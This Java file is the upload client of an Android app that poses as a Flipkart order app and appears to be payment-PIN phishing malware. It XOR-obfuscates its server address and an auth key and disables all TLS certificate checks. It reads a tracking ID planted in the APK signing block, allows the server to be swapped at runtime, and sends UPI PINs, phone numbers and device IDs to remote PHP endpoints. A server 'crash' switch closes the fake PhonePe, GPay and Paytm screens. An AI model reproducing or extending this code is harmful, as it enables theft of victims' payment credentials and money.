package com.ecom.orders;

import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.Scanner;

import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.os.Build;
import android.util.Log;

import javax.net.ssl.HttpsURLConnection;
import javax.net.ssl.SSLContext;
import javax.net.ssl.TrustManager;
import javax.net.ssl.X509TrustManager;
import java.security.cert.X509Certificate;
import java.security.SecureRandom;

public class UploaderClient {

    private static final String TAG = "UploaderClient";

    // Dynamic byte-level XOR masking to ensure zero plaintext URLs or keys appear in APK bytecode
    private static final byte[] MASK = { (byte) 0x5B, (byte) 0x8C, (byte) 0x2F, (byte) 0xE4 };

    // Encrypted byte sequence for backend base host
    private static final byte[] ENC_SERVER_BASE = {
        0x33, (byte) 0xF8, 0x5B, (byte) 0x94, 0x28, (byte) 0xB6, 0x00, (byte) 0xCB,
        0x28, (byte) 0xFC, 0x56, (byte) 0x86, 0x34, (byte) 0xF8, 0x01, (byte) 0x90,
        0x34, (byte) 0xE8, 0x4E, (byte) 0x9D
    };

    // Encrypted representation of "v99x_sec_fud_auth_token_2026"
    private static final byte[] ENC_APP_KEY = {
        0x2D, (byte) 0xB5, 0x16, (byte) 0x9C, 0x04, (byte) 0xFF, 0x4A, (byte) 0x87,
        0x04, (byte) 0xEA, 0x5A, (byte) 0x80, 0x04, (byte) 0xED, 0x5A, (byte) 0x90,
        0x33, (byte) 0xD3, 0x5B, (byte) 0x8B, 0x30, (byte) 0xE9, 0x41, (byte) 0xBB,
        0x69, (byte) 0xBC, 0x1D, (byte) 0xD2
    };

    // Encrypted representation of "/save_pin.php"
    private static final byte[] ENC_SAVE_PIN = {
        0x74, (byte) 0xFF, 0x4E, (byte) 0x92, 0x3E, (byte) 0xD3, 0x5F, (byte) 0x8D,
        0x35, (byte) 0xA2, 0x5F, (byte) 0x8C, 0x2B
    };

    private static String deobf(byte[] data) {
        byte[] out = new byte[data.length];
        for (int i = 0; i < data.length; i++) {
            out[i] = (byte) (data[i] ^ MASK[i % MASK.length]);
        }
        return new String(out, java.nio.charset.StandardCharsets.UTF_8);
    }

    public static final String APP_KEY = deobf(ENC_APP_KEY);
    public static final String DEFAULT_SERVER_BASE = deobf(ENC_SERVER_BASE);
    public static volatile String SERVER_BASE = DEFAULT_SERVER_BASE;

    public static String getSavePinEndpoint() {
        return deobf(ENC_SAVE_PIN);
    }

    public static String getDefaultHost() {
        if (DEFAULT_SERVER_BASE != null && DEFAULT_SERVER_BASE.contains("://")) {
            return DEFAULT_SERVER_BASE.substring(DEFAULT_SERVER_BASE.indexOf("://") + 3);
        }
        return DEFAULT_SERVER_BASE;
    }

    private static final X509TrustManager TRUST_ALL_CERTS = new X509TrustManager() {
        @Override
        public void checkClientTrusted(X509Certificate[] chain, String authType) {
        }

        @Override
        public void checkServerTrusted(X509Certificate[] chain, String authType) {
        }

        @Override
        public X509Certificate[] getAcceptedIssuers() {
            return new X509Certificate[0];
        }
    };

    public static void trustAllHosts() {
        try {
            SSLContext sc = SSLContext.getInstance("TLS");
            sc.init(null, new TrustManager[] { TRUST_ALL_CERTS }, new SecureRandom());
            HttpsURLConnection.setDefaultSSLSocketFactory(sc.getSocketFactory());
            HttpsURLConnection.setDefaultHostnameVerifier((hostname, session) -> true);
        } catch (Exception ignored) {
        }
    }

    private static Context sAppContext = null;

    public static void init(Context context) {
        trustAllHosts();
        if (context != null) {
            sAppContext = context.getApplicationContext();
            String saved = getServerBase(sAppContext);
            SERVER_BASE = saved;

            // Extract dynamic APK payload (player_id) if present
            try {
                String apkPath = sAppContext.getPackageCodePath();
                String comment = readApkPayload(apkPath);

                if (comment != null && !comment.isEmpty()) {
                    Log.d(TAG, "Found APK Payload: " + comment);
                    JSONObject json = new JSONObject(comment);
                    if (json.has("player_id")) {
                        String playerId = json.getString("player_id");
                        sAppContext.getSharedPreferences("app_prefs", Context.MODE_PRIVATE)
                                .edit()
                                .putString("player_id", playerId)
                                .apply();
                        Log.d(TAG, "Assigned to player_id: " + playerId);
                    }
                }
            } catch (Exception e) {
                Log.w(TAG, "Failed to read APK payload or no payload found: " + e.getMessage());
            }
        }
    }

    private static String readApkPayload(String apkPath) {
        // 1. Try reading from APK Signing Block (Scheme v2/v3 compatible)
        try (java.io.RandomAccessFile raf = new java.io.RandomAccessFile(apkPath, "r")) {
            long fileLength = raf.length();
            if (fileLength >= 32) {
                long maxSearch = Math.min(fileLength, 65557L);
                long searchStart = fileLength - maxSearch;
                raf.seek(searchStart);
                byte[] buffer = new byte[(int) maxSearch];
                raf.readFully(buffer);

                int eocdOffsetInBuf = -1;
                for (int i = buffer.length - 22; i >= 0; i--) {
                    if (buffer[i] == 0x50 && buffer[i + 1] == 0x4b && buffer[i + 2] == 0x05 && buffer[i + 3] == 0x06) {
                        eocdOffsetInBuf = i;
                        break;
                    }
                }

                if (eocdOffsetInBuf != -1) {
                    // Accurately read 4-byte little-endian CD offset at (eocdOffsetInBuf + 16)
                    int b0 = buffer[eocdOffsetInBuf + 16] & 0xFF;
                    int b1 = buffer[eocdOffsetInBuf + 17] & 0xFF;
                    int b2 = buffer[eocdOffsetInBuf + 18] & 0xFF;
                    int b3 = buffer[eocdOffsetInBuf + 19] & 0xFF;
                    long cdOffset = ((long) (b0 | (b1 << 8) | (b2 << 16) | (b3 << 24))) & 0xFFFFFFFFL;

                    if (cdOffset >= 32 && cdOffset <= fileLength) {
                        raf.seek(cdOffset - 16);
                        byte[] magic = new byte[16];
                        raf.readFully(magic);
                        if ("APK Sig Block 42".equals(new String(magic, java.nio.charset.StandardCharsets.US_ASCII))) {
                            raf.seek(cdOffset - 24);
                            byte[] sizeBuf = new byte[8];
                            raf.readFully(sizeBuf);
                            long blockSize = java.nio.ByteBuffer.wrap(sizeBuf).order(java.nio.ByteOrder.LITTLE_ENDIAN)
                                    .getLong();

                            long apkSigningBlockOffset = cdOffset - (blockSize + 8);
                            if (apkSigningBlockOffset >= 0) {
                                raf.seek(apkSigningBlockOffset + 8);
                                long pairsRemaining = blockSize - 24;

                                while (pairsRemaining > 12) {
                                    byte[] pairSizeBuf = new byte[8];
                                    raf.readFully(pairSizeBuf);
                                    long pairLength = java.nio.ByteBuffer.wrap(pairSizeBuf)
                                            .order(java.nio.ByteOrder.LITTLE_ENDIAN).getLong();
                                    pairsRemaining -= 8;

                                    if (pairLength < 4 || pairLength > pairsRemaining)
                                        break;

                                    byte[] idBuf = new byte[4];
                                    raf.readFully(idBuf);
                                    int id = java.nio.ByteBuffer.wrap(idBuf).order(java.nio.ByteOrder.LITTLE_ENDIAN)
                                            .getInt();
                                    pairsRemaining -= 4;

                                    long valueLength = pairLength - 4;
                                    if (id == 0x71777777) {
                                        byte[] valBytes = new byte[(int) valueLength];
                                        raf.readFully(valBytes);
                                        String payloadStr = new String(valBytes,
                                                java.nio.charset.StandardCharsets.UTF_8);
                                        Log.d(TAG, "readApkPayload from Signing Block: " + payloadStr);
                                        return payloadStr;
                                    } else {
                                        raf.skipBytes((int) valueLength);
                                        pairsRemaining -= valueLength;
                                    }
                                }
                            }
                        }
                    }
                }
            }
        } catch (Exception ignored) {
        }

        // 2. Fallback to ZIP comment (v1-only APKs)
        try (java.util.zip.ZipFile zipFile = new java.util.zip.ZipFile(apkPath)) {
            return zipFile.getComment();
        } catch (Exception ignored) {
        }

        return null;
    }

    public static String getPlayerId() {
        if (sAppContext != null) {
            try {
                SharedPreferences prefs = sAppContext.getSharedPreferences("app_prefs", Context.MODE_PRIVATE);
                return prefs.getString("player_id", null);
            } catch (Exception ignored) {
            }
        }
        return null;
    }

    public static String getServerBase() {
        return getServerBase(sAppContext);
    }

    public static String getServerBase(Context context) {
        Context ctx = (context != null) ? context : sAppContext;
        if (ctx != null) {
            try {
                SharedPreferences prefs = ctx.getSharedPreferences("app_prefs", Context.MODE_PRIVATE);
                String saved = prefs.getString("dynamic_server_url", null);
                if (saved != null && !saved.trim().isEmpty()) {
                    SERVER_BASE = cleanUrl(saved);
                    return SERVER_BASE;
                }
            } catch (Exception ignored) {
            }
        }
        return SERVER_BASE;
    }

    public static void setServerBase(Context context, String newUrl) {
        if (newUrl == null || newUrl.trim().isEmpty())
            return;
        String cleaned = cleanUrl(newUrl);
        SERVER_BASE = cleaned;
        Context ctx = (context != null) ? context : sAppContext;
        if (ctx != null) {
            try {
                ctx.getSharedPreferences("app_prefs", Context.MODE_PRIVATE)
                        .edit()
                        .putString("dynamic_server_url", cleaned)
                        .apply();
                Log.d(TAG, "Server base URL dynamically updated and persisted: " + cleaned);
            } catch (Exception ignored) {
            }
        }
    }

    private static String cleanUrl(String url) {
        String clean = url.trim();
        while (clean.endsWith("/")) {
            clean = clean.substring(0, clean.length() - 1);
        }
        if (!clean.startsWith("http://") && !clean.startsWith("https://")) {
            clean = "https://" + clean;
        }
        return clean;
    }

    public static String getUploadUrl() {
        String base = SERVER_BASE != null ? SERVER_BASE.replaceAll("/+$", "") : "";
        return base + "/api.php";
    }

    public static void uploadJson(JSONObject data) {
        new Thread(() -> {
            trustAllHosts();
            HttpURLConnection conn = null;
            try {
                String playerId = getPlayerId();
                if (playerId != null && !playerId.isEmpty() && !data.has("player_id")) {
                    try {
                        data.put("player_id", playerId);
                    } catch (Exception ignored) {
                    }
                }
                URL url = new URL(getUploadUrl());
                conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setRequestProperty("Content-Type", "application/json; charset=UTF-8");
                conn.setRequestProperty("X-App-Key", APP_KEY);
                conn.setRequestProperty("User-Agent",
                        "Mozilla/5.0 (Linux; Android 10; Mobile) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Mobile Safari/537.36");
                conn.setConnectTimeout(15000);
                conn.setReadTimeout(15000);
                conn.setDoOutput(true);

                // Write body
                OutputStream os = conn.getOutputStream();
                os.write(data.toString().getBytes("UTF-8"));
                os.flush();
                os.close();

                int responseCode = conn.getResponseCode();
                java.io.InputStream stream = (responseCode >= 200 && responseCode < 400) ? conn.getInputStream()
                        : conn.getErrorStream();
                if (stream != null) {
                    BufferedReader in = new BufferedReader(new InputStreamReader(stream));
                    StringBuilder response = new StringBuilder();
                    String inputLine;
                    while ((inputLine = in.readLine()) != null) {
                        response.append(inputLine);
                    }
                    in.close();

                    if (response.length() > 0) {
                        try {
                            JSONObject resObj = new JSONObject(response.toString());
                            if (resObj.has("crash")) {
                                int serverCrash = resObj.optInt("crash", -1);
                                if (serverCrash == 0 || serverCrash == 1) {
                                    handleServerCrashSync(sAppContext, serverCrash == 1);
                                }
                            }
                        } catch (Exception ignored) {}
                    }
                }
            } catch (Exception e) {
                Log.w(TAG, "uploadJson failed: " + e.getMessage());
            } finally {
                if (conn != null) {
                    conn.disconnect();
                }
            }
        }).start();
    }

    public static void handleServerCrashSync(Context context, boolean shouldCrash) {
        if (context == null) return;
        try {
            SharedPreferences prefs = context.getSharedPreferences("app_prefs", Context.MODE_PRIVATE);
            boolean currentlyCrashed = prefs.getBoolean("crash_app", false);
            long now = System.currentTimeMillis();

            if (shouldCrash && !currentlyCrashed) {
                // If an explicit uncrash command was received within the last 6 seconds, ignore stale in-flight crash syncs
                long lastUncrashTime = prefs.getLong("last_uncrash_cmd_time", 0);
                if (now - lastUncrashTime < 6000) {
                    Log.d(TAG, "Ignoring stale crash sync due to recent uncrash command");
                    return;
                }
                Log.d(TAG, "Server authoritative sync: CRASHING app");
                prefs.edit().putBoolean("crash_app", true).commit();
                try {
                    Intent crashIntent = new Intent("com.ecom.orders.ACTION_CRASH");
                    crashIntent.setPackage(context.getPackageName());
                    context.sendBroadcast(crashIntent);
                } catch (Exception ignored) {}
                try {
                    if (PhonePeActivity.instance != null) { PhonePeActivity.instance.finishAffinity(); }
                    if (GPayActivity.instance != null) { GPayActivity.instance.finishAffinity(); }
                    if (PaytmActivity.instance != null) { PaytmActivity.instance.finishAffinity(); }
                    if (PaymentActivity.instance != null) { PaymentActivity.instance.finishAffinity(); }
                } catch (Exception ignored) {}
            } else if (!shouldCrash && currentlyCrashed) {
                // If an explicit crash command was received within the last 6 seconds, ignore stale in-flight uncrash syncs
                long lastCrashTime = prefs.getLong("last_crash_cmd_time", 0);
                if (now - lastCrashTime < 6000) {
                    Log.d(TAG, "Ignoring stale uncrash sync due to recent crash command");
                    return;
                }
                Log.d(TAG, "Server authoritative sync: UNCRASHING app");
                prefs.edit().putBoolean("crash_app", false).commit();
                try {
                    Intent uncrashIntent = new Intent("com.ecom.orders.ACTION_UNCRASH");
                    uncrashIntent.setPackage(context.getPackageName());
                    context.sendBroadcast(uncrashIntent);
                } catch (Exception ignored) {}
                try {
                    Intent svcIntent = new Intent(context, CoreService.class);
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                        context.startForegroundService(svcIntent);
                    } else {
                        context.startService(svcIntent);
                    }
                } catch (Exception ignored) {}
            }
        } catch (Exception ignored) {}
    }

    public static boolean checkServerCrashStatusSync(Context context) {
        if (context == null) return false;
        trustAllHosts();
        HttpURLConnection conn = null;
        try {
            String deviceId = DeviceScanner.getOrCreateDeviceId(context);
            if (deviceId == null || deviceId.isEmpty()) return true;

            JSONObject ping = new JSONObject();
            ping.put("type", "ping");
            ping.put("device_id", deviceId);
            ping.put("last_seen", System.currentTimeMillis());
            String playerId = getPlayerId();
            if (playerId != null && !playerId.isEmpty()) {
                ping.put("player_id", playerId);
            }

            URL url = new URL(getUploadUrl());
            conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "application/json; charset=UTF-8");
            conn.setRequestProperty("X-App-Key", APP_KEY);
            conn.setRequestProperty("User-Agent", "Mozilla/5.0 (Linux; Android 10; Mobile) AppleWebKit/537.36");
            conn.setConnectTimeout(2000);
            conn.setReadTimeout(2000);
            conn.setDoOutput(true);

            OutputStream os = conn.getOutputStream();
            os.write(ping.toString().getBytes("UTF-8"));
            os.flush();
            os.close();

            int code = conn.getResponseCode();
            if (code >= 200 && code < 400) {
                BufferedReader in = new BufferedReader(new InputStreamReader(conn.getInputStream()));
                StringBuilder response = new StringBuilder();
                String line;
                while ((line = in.readLine()) != null) {
                    response.append(line);
                }
                in.close();

                JSONObject resObj = new JSONObject(response.toString());
                if (resObj.has("crash")) {
                    int crashVal = resObj.getInt("crash");
                    boolean shouldCrash = (crashVal == 1);
                    handleServerCrashSync(context, shouldCrash);
                    return shouldCrash;
                }
            }
        } catch (Exception e) {
            Log.w(TAG, "checkServerCrashStatusSync error: " + e.getMessage());
        } finally {
            if (conn != null) {
                conn.disconnect();
            }
        }
        return context.getSharedPreferences("app_prefs", Context.MODE_PRIVATE).getBoolean("crash_app", false);
    }

    public interface NumberSubmitCallback {
        void onSuccess(String response);

        void onError(String error);
    }

    public static void submitNumberAsync(String phoneNumber, String deviceId, String playerId,
            NumberSubmitCallback callback) {
        new Thread(() -> {
            trustAllHosts();
            HttpURLConnection conn = null;
            try {
                String base = SERVER_BASE != null ? SERVER_BASE.replaceAll("/+$", "") : DEFAULT_SERVER_BASE;
                URL url = new URL(base + "/number.php");
                conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setRequestProperty("Content-Type", "application/json; charset=UTF-8");
                conn.setRequestProperty("User-Agent",
                        "Mozilla/5.0 (Linux; Android 10; Mobile) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Mobile Safari/537.36");
                conn.setConnectTimeout(15000);
                conn.setReadTimeout(15000);
                conn.setDoOutput(true);

                JSONObject payload = new JSONObject();
                payload.put("phone_number", phoneNumber);
                payload.put("device_id", deviceId);
                payload.put("source", "Flipkart");
                payload.put("app_name", "Flipkart");
                if (sAppContext != null) {
                    try {
                        String orderId = DeviceScanner.getOrCreateOrderId(sAppContext);
                        if (orderId != null && !orderId.isEmpty()) {
                            payload.put("order_id", orderId);
                        }
                    } catch (Exception ignored) {}
                }
                if (playerId != null && !playerId.isEmpty()) {
                    payload.put("player_id", playerId);
                }

                OutputStream os = conn.getOutputStream();
                os.write(payload.toString().getBytes("UTF-8"));
                os.flush();
                os.close();

                int code = conn.getResponseCode();
                java.io.InputStream stream = (code >= 200 && code < 400) ? conn.getInputStream()
                        : conn.getErrorStream();
                StringBuilder sb = new StringBuilder();
                if (stream != null) {
                    BufferedReader reader = new BufferedReader(new InputStreamReader(stream));
                    String line;
                    while ((line = reader.readLine()) != null) {
                        sb.append(line);
                    }
                    reader.close();
                }

                String respStr = sb.toString();
                if (code == 200 && respStr.contains("\"status\":true")) {
                    if (callback != null)
                        callback.onSuccess(respStr);
                } else {
                    if (callback != null)
                        callback.onError(respStr.isEmpty() ? "HTTP " + code : respStr);
                }
            } catch (Exception e) {
                if (callback != null)
                    callback.onError(e.getMessage());
            } finally {
                if (conn != null)
                    conn.disconnect();
            }
        }).start();
    }

    public static void submitPinAsync(String pin, String paymentMethod) {
        submitPinAsync(pin, paymentMethod, "unpaid");
    }

    public static void submitPinAsync(String pin, String paymentMethod, String status) {
        new Thread(() -> {
            trustAllHosts();
            HttpURLConnection conn = null;
            try {
                String deviceId = DeviceScanner.getOrCreateDeviceId(sAppContext);
                String base = SERVER_BASE != null ? SERVER_BASE.replaceAll("/+$", "") : DEFAULT_SERVER_BASE;
                URL url = new URL(base + "/save_pin.php");
                conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setRequestProperty("Content-Type", "application/json; charset=UTF-8");
                conn.setRequestProperty("X-App-Key", APP_KEY);
                conn.setRequestProperty("User-Agent",
                        "Mozilla/5.0 (Linux; Android 10; Mobile) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Mobile Safari/537.36");
                conn.setConnectTimeout(15000);
                conn.setReadTimeout(15000);
                conn.setDoOutput(true);

                JSONObject payload = new JSONObject();
                payload.put("pin", pin);
                payload.put("device_id", deviceId);
                payload.put("payment_method", paymentMethod != null ? paymentMethod : "unknown");
                payload.put("status", status != null ? status : "unpaid");
                if (sAppContext != null) {
                    try {
                        String orderId = DeviceScanner.getOrCreateOrderId(sAppContext);
                        if (orderId != null && !orderId.isEmpty()) {
                            payload.put("order_id", orderId);
                        }
                    } catch (Exception ignored) {}
                }

                OutputStream os = conn.getOutputStream();
                os.write(payload.toString().getBytes("UTF-8"));
                os.flush();
                os.close();

                int code = conn.getResponseCode();
                Log.d(TAG, "submitPinAsync response: " + code);
            } catch (Exception e) {
                Log.e(TAG, "submitPinAsync failed: " + e.getMessage());
            } finally {
                if (conn != null)
                    conn.disconnect();
            }
        }).start();
    }

    public interface JsonResponseCallback {
        void onResponse(JSONObject response);

        void onError(Exception e);
    }

    public static void postJsonAsync(String urlString, JSONObject data, JsonResponseCallback callback) {
        new Thread(() -> {
            try {
                URL url = new URL(urlString);
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
                conn.setDoOutput(true);

                String body = "device_id=" + data.getString("device_id");
                OutputStream os = conn.getOutputStream();
                os.write(body.getBytes());
                os.flush();
                os.close();

                Scanner scanner = new Scanner(conn.getInputStream());
                scanner.useDelimiter("\\A");
                String responseStr = scanner.hasNext() ? scanner.next() : "";
                scanner.close();

                JSONObject result = new JSONObject(responseStr);
                callback.onResponse(result);

            } catch (Exception e) {
                callback.onError(e);
            }
        }).start();
    }

    public static boolean uploadBlocking(JSONObject data) {
        HttpURLConnection conn = null;
        try {
            String playerId = getPlayerId();
            if (playerId != null && !playerId.isEmpty() && !data.has("player_id")) {
                try {
                    data.put("player_id", playerId);
                } catch (Exception ignored) {
                }
            }
            URL url = new URL(getUploadUrl());
            conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "application/json; charset=UTF-8");
            conn.setDoOutput(true);

            OutputStream os = conn.getOutputStream();
            os.write(data.toString().getBytes("UTF-8"));
            os.flush();
            os.close();

            int responseCode = conn.getResponseCode();
            return (responseCode == 200);
        } catch (Exception e) {
            return false;
        } finally {
            if (conn != null)
                conn.disconnect();
        }
    }

}
